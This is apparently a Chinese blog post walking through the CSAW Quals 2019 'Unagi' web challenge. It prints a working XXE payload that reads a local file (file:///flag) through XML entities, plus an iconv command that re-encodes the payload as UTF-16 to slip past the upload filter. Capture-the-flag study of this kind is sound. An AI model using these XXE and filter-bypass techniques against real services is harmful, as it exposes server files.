---
title: "[CSAWQual 2019]Web_Unagi"
category: "笔记"
date: "2024-07-15T15:13:00+08:00"
slug: "csawqual-2019-web-unagi"
excerpt: "xml,文件上传"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 17
image: "/assets/template/hero-music.webp"
cardPosition: "50% 50%"
---

## xml,文件上传

![](/assets/legacy/f531d83c9ba5.webp)

打开题目后可以看到明显的文件上传，从here中可以看到一些提示

![](/assets/legacy/cce0fe4eb979.webp)

已经把xml喂到嘴里了就差直接给我payload了

![](/assets/legacy/c302188f73a5.webp)

从这里可以看到他给的一些数据内容，我们可以大概看到有什么数据存放在里面，直接构造payload

```
<?xml version='1.0'?>
<!DOCTYPE users [
<!ENTITY xxe SYSTEM "file:///flag" >]>
<users>
    <user>
        <username>&xxe;</username>
        <password>&xxe;</password>
        <name>&xxe;</name>
        <email>&xxe;</email>
        <group>&xxe;</group>
        <intro>&xxe;</intro>
    </user>
</users>
```

直接传发现没法传，很明显是碰见waf了，这里我去找到了xxe的waf：[https://xz.aliyun.com/t/4059?time\_\_1311=n4%2Bxni0QG%3DoCuRgDlxGObCDOYa6dxAKDC8n0eD](https://xz.aliyun.com/t/4059?time__1311=n4%2Bxni0QG%3DoCuRgDlxGObCDOYa6dxAKDC8n0eD)
这里我用的是utf-8转码为utf-16绕过的

```
iconv -f utf8 -t utf-16 2.xml>1.xml
```

![](/assets/legacy/395eba58efaf.webp)

即可得到转码后的文件直接上传
直接上传之后发现可以得到flag

![](/assets/legacy/aa02b2919e86.webp)
